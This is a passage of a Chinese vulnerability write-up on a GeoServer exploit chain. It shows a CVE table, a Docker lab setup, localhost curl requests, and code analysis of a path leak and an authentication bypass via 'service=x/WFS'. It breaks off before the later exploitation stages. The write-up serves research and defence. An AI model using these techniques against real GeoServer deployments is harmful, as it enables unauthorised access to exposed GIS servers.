#  GeoServer 从预认证 RCE 到哥斯拉内存马  
原创 whoami0002
                    whoami0002  SecurityPaper   2026-12-01 09:37  
  
本文首发于先知社区：   
https://xz.aliyun.com/news/93520[40]  
 GeoServer 是开源地理空间数据服务器，基于 Java 实现，用于发布 WMS、WFS（Web 要素服务，供业务系统按范围与属性查询矢量数据）、WCS 等 OGC 标准服务，承载政务、测绘、自然资源及行业 GIS 平台的图层与空间数据。  
## 一、漏洞说明  
<table><thead><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">漏洞节</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">根因</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVSS</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">Advisory</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE</span></section></td></tr></thead><tbody><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">超长存储查询 ID 泄露数据目录路径</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">文件系统报错链被 OWS 异常构建器整条拼进公开响应</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">6.9（中危）</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-4v26-c537-jvxc</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-129244</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">service=x/WFS</span></code><section><span leaf=""> 绕过服务安全规则</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">Dispatcher 剥掉 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">x/</span></code><span leaf=""> 找到真服务执行，安检回调读到的却仍是 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">x/WFS</span></code></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">8.8（高危）</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-rv5g-g2r9-58rj</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-129243</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">存储查询 XInclude 任意本地文件读</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">转义文本落盘时被二次解析成活的 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">xi:include</span></code><span leaf="">，重载解析器 XInclude 开启且 resolver 为 null</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">8.6（高危，CVSS 3.1）</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-39mw-5chv-jh47</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-120705</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">remember-me 密钥可预测</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">签名密钥存数据目录且默认值 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">geoserver</span></code><span leaf="">，配合摘要可直接伪造管理员 Cookie</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">9.2（严重）</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-hgm3-wq4h-8vvq</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-129245</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">JDBC 用户服务反序列化</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">用户属性用 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">getObject()</span></code><span leaf=""> 读取，HSQLDB </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">OTHER</span></code><span leaf=""> 列字节被无过滤反序列化</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">8.6（高危）</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-9wf2-fcgq-vxhq</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-129242</span></section></td></tr></tbody></table>  
五个洞都是"默认安装即可触发"：不需要扩展插件，不需要改配置，也不需要知道管理员密码。链路成立的前提是默认 admin  
 账号处于启用状态。  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaaGde25xK4fcfBiaZF5VB7KnSv7DCyNFzK7Kib47fKK5A3Aib0iameStvO0schK2ECyco8voibImxGyicUK6NvLaWUyPjhvaIA3JpMCM/640?wx_fmt=png&from=appmsg "null")  
## 二、基本信息  
<table><thead><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">公开时间</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">2026-11-23</span></section></td></tr></thead><tbody><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">编号</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">CVE-2026-129242 / -129243 / -129244 / -129245 / -120705</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">威胁类型</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">预认证远程代码执行</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">利用条件</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">网络可达 WFS 与 REST 端点；默认 </span><code style="box-sizing: border-box;margin: 0px;padding: 3px 5px;text-align: left;color: rgb(255, 53, 2);line-height: 1.5;font-size: 11.52px;font-family: &#34;Operator Mono&#34;, Consolas, Monaco, Menlo, monospace;background: rgb(248, 245, 236);border-radius: 2px;"><span leaf="">admin</span></code><span leaf=""> 启用</span></section></td></tr></tbody></table>## 三、受影响版本  
  
•<= 2.27.6  
•2.28.0 ~ 2.28.5  
•3.0.0 ~ 3.0.1  
  
修复版本：2.27.7、2.28.6、3.0.2。  
## 四、影响组件  
  
GeoServer 是 OSGeo 旗下用得最广的开源地理空间数据服务器，基于 GeoTools + Spring 实现，按 OGC 标准（WMS/WFS/WCS/WMTS）发布地图与矢量数据，大量出现在 GIS 平台、测绘、自然资源、气象和政企内网的对外服务里。它的数据目录不仅放图层配置，还放整套安全配置：security/config.xml  
 里存 remember-me 签名密钥，security/usergroup/default/users.xml  
 里存用户密码摘要——这条链的中间两个漏洞读的正是这两个文件。默认发行版还捆绑了 HSQLDB 驱动和 DBCP 连接池，给最后一个漏洞的反序列化提供了现成 sink；而它跑在 Tomcat 11 / OpenJDK 21 上，也让后半程的内存马落地绕不开当代 JDK 的模块系统。  
## 五、利用条件  
  
1.  
目标 GeoServer 的 WFS 端点（/geoserver/wfs  
）和 REST API 网络可达；  
2.  
数据目录里 default  
 用户组的 admin  
 账号处于启用状态（默认安装满足）；  
## 六、环境搭建  
### 1、环境拓扑  
```
Windows 11 宿主机 (Docker 29.9.3)
 ├─ gs300      geoserver:3.0.0  → 127.0.0.1:18080/geoserver   漏洞版（复现用）
 ├─ gs302      geoserver:3.0.2  → 127.0.0.1:18081/geoserver   修复版（对照用）
 └─ gs300dbg   geoserver:3.0.0  → 127.0.0.1:18082/geoserver + JDWP *:5005（断点用）
```  
  
镜像均为官方 docker.osgeo.org/geoserver  
。3.0.0 内部是 OpenJDK 21.0.11 + Tomcat 11.0.22，数据目录 /opt/geoserver_data/  
，context 为 /geoserver  
。  
### 2、起容器  
```
docker pull docker.osgeo.org/geoserver:3.0.0
docker pull docker.osgeo.org/geoserver:3.0.2

docker run -d --name gs300 -p 18080:8080 docker.osgeo.org/geoserver:3.0.0
docker run -d --name gs302  -p 18081:8080 docker.osgeo.org/geoserver:3.0.2
```  
  
调试容器在 EXTRA_JAVA_OPTS  
 里注入 JDWP agent，其余环境完全一致：  
```
docker run -d --name gs300dbg -p 18082:8080 -p 5005:5005 \
  -e EXTRA_JAVA_OPTS="-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:5005" \
  docker.osgeo.org/geoserver:3.0.0
```  
### 3、调试器与基线  
  
等 Web 界面就绪（返回 302、跳到登录页即正常）：  
```
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:18080/geoserver/web/
```  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaasqCTicaCqKaTNoKrrSafoK06Av0v6rkzs2MesZUeicShEOawPtz7wtRSGexibHTb1RJTlKzYcbtENrWhCncHkCxhu52Niam34NPM/640?wx_fmt=png&from=appmsg "null")  
  
jdb 直接用容器里的 JDK（/opt/java/openjdk/bin/jdb  
），通过 docker exec -i  
 attach 同容器的 5005 端口。  
  
基线一，匿名查询一个不存在的存储查询：  
```
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:GetFeature service=\"WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQuery id=\"no-such-query\"/></wfs:GetFeature>"
```  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaaMlHsM1mWwNueQOrvGAwNWBZ9tB85A83QGJr3P0caRSKZm7iaaQTXgdhIBib4bbFlAd39qV932sWDBXwOuibFvicrRiaVfcFwPux40/640?wx_fmt=png&from=appmsg "null")  
  
看到 ows:ExceptionReport  
，内容是 No such stored query: no_such_query  
，不含任何文件路径。  
  
基线二，匿名创建存储查询：  
```
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:18080/geoserver/wfs \
  -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?><wfs:CreateStoredQuery service="WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0"><wfs:StoredQueryDefinition id="probe1"><wfs:QueryExpressionText returnFeatureTypes="" language="urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression" isPrivate="false"><wfs:Query typeNames="">test</wfs:Query></wfs:QueryExpressionText></wfs:StoredQueryDefinition></wfs:CreateStoredQuery>'
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZicJMEiaLRGt9KicyOd18dWfKukwYDlfFd9PiaduiaFOfM27AvcwdF207TFsBXyKjuuBw7EDHy10yyxsGLMyFNQ4gia6aIaIoHak5ia4/640?wx_fmt=png&from=appmsg "null")  
  
返回 401——services.properties  
 里 wfs.CreateStoredQuery=ADMIN,GROUP_ADMIN  
 这条规则在正常工作，它就是漏洞二要绕过的对象。  
## 七、漏洞分析  
  
以下源码取自   
https://github.com/geoserver/geoserver/tree/3.0.0，GeoTools[1]  
 部分取自 tag 35.0  
。  
### 1、漏洞一：超长存储查询 ID 把数据目录顶出来（CVE-2026-129244）  
  
**代码位置**  
：  
  
•  
抛异常的 getType()  
：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/platform/src/main/java/org/geoserver/platform/resource/FileSystemResourceStore.java[#L416]()  
-L432[2]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaYdlTEeUmRULjNTGnLjxI4OdHAGDiawN7BqWfrKMhWOuIQHA5ibGd2lrWC8pXiaSXccaVwlhpU3SwNN5udtCv5c6hKWJMCvzhP31M/640?wx_fmt=png&from=appmsg "null")  
  
WFS 存储查询（stored query）是具名保存的查询，GeoServer 把名字映射成数据目录下的文件。名字进文件系统前唯一的处理是 toFilename()  
——只删非常规字符再拼 .xml  
，**没有长度限制**  
。4092 个 A  
 拼上目录前缀就超过 Linux 单路径 4096 上限，Files.readAttributes()  
 抛 File name too long  
。问题在 gs-platform  
 的 FileSystemResourceStore.java  
 怎么处理这个 IO 错误：  
```
@Override
public Type getType() {
    try {
        BasicFileAttributes attributes =
                java.nio.file.Files.readAttributes(file.toPath(), BasicFileAttributes.class);
        ...
    } catch (NoSuchFileException e) {
        return Type.UNDEFINED;
    } catch (IOException e) {
        throw new IllegalStateException(e);      // 把带路径的 IOException 原样包着往上抛
    }
}
```  
  
IllegalStateException  
 一路冒到 getStoredQuery()  
 的 catch，StoredQueryProvider.java:192  
 把 e  
 挂在 RuntimeException  
 后面。最后 gs-ows  
 的 Ows11Util  
 构建 OWS 异常响应时用 OwsUtils.dumpExceptionMessages(exception, sb, true)  
 递归收集整条 cause 链的消息——文件系统异常的 message 带着完整路径，直接进了公开响应体。掐掉已知的 /wfs/query/<id>.xml  
 后缀就是数据目录。  
  
单独看这个漏洞只是信息泄露，但它是后面 XInclude 读绝对路径文件的前置：xi:include href  
 需要绝对路径。  
  
•  
包 RuntimeException  
 的 getStoredQuery()  
 与无长度限制的 toFilename()  
https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java[#L177]()  
-L193[3]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvabB2YMaKyX4FUfuiccU5BjJPLjAAgICM1Htvp4JjFII30aR1qXnZV4j1DGzpl4fxSfw5mlJjSldkdFmE0BpicV32jC3tXfDZm3aM/640?wx_fmt=png&from=appmsg "null")  
  
•  
把 cause 链拼进响应的 Ows11Util  
 与 OwsUtils.dumpExceptionMessages  
  
https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/util/OwsUtils.java[4]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaaRZS1sGLflCjTDFsMtljZH7gUUGib67CcHkibBiabCicY9EicnCbRktNEwDedN38vsqJTLia2nOFN8HBcHxYsPzmdobOVTanY54kucg/640?wx_fmt=png&from=appmsg "null")  
### 2、漏洞二：x/WFS 一个名字两种读法（CVE-2026-129243）  
  
**代码位置**  
：  
  
•  
剥斜杠的 Dispatcher.findService()  
 与不回写服务名的 service()  
：  
  
https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/Dispatcher.java[#L1258]()  
-L1267[5]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaasmZNCLfD17HIBy8VIIV33FYyD50UzZCwv7NLWcSBujEnBibUrsBuj1nmIFichwpfs1XwGIxicyVibALKib8rb9gbKia10hUQRkibe48/640?wx_fmt=png&from=appmsg "null")  
  
规则按"服务名.方法名"匹配，这里要求服务名等于 wfs  
。而 gs-ows  
 的 Dispatcher.findService()  
 对带斜杠的服务标识有个历史逻辑——斜杠前缀被当作 workspace 上下文剥掉：  
```
1258:    Service findService(String id, String ver, String namespace) throws ServiceException {
1265:        if (id.contains("/")) {
1266:            id = id.substring(id.indexOf("/") + 1);
1267:        }
```  
  
注意 1266 行改的只是**局部变量**id  
，用于查找真实服务 bean。查到后回到 service()  
 方法，674 行只把服务描述符挂到请求上，**没有回写规范化的服务名**  
。于是安检回调读到的 request.getService()  
 还是 x/WFS  
，没有任何规则能匹配 x/WFS  
，角色检查整个跳过。  
  
jdb 断点命中 OperationSecurityCallback.java:48  
 时，匿名 CreateStoredQuery  
 请求的现场值：  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaYypqfky3E6K0QibZWJB6tzlYzweBUAibWYiaLhQc6YKfjkCNdcSUACfydmmgt2xmsOhLCgICcPYdmOCo3SrDXML78CaOAPhC62g8/640?wx_fmt=png&from=appmsg "null")  
  
同一个请求换成 service=WFS  
 再打一遍，同一断点处 request.service = "WFS"  
。两个请求都到了 WFS 引擎（栈一样），差别只在安检读到的名字：前者 HTTP 200 存储成功，后者 401。  
  
•  
规则匹配的 OperationSecurityCallback.operationDispatched()  
：  
  
https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/OperationSecurityCallback.java[#L47]()  
-L64[6]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09Pvaa0UibyDnYHzKAeCSpJ4JU7qQiaicR8XNia54BAq1Yhqic6Ckr0gFnhHeANoJ1K80IZia9S140oMftwVaiawPnibd8Sx6NCf4jnzFVoQWY/640?wx_fmt=png&from=appmsg "null")  
  
•  
被绕过的规则表：运行时文件 /opt/geoserver_data/security/services.properties:9-10  
，仓库里的模板在  
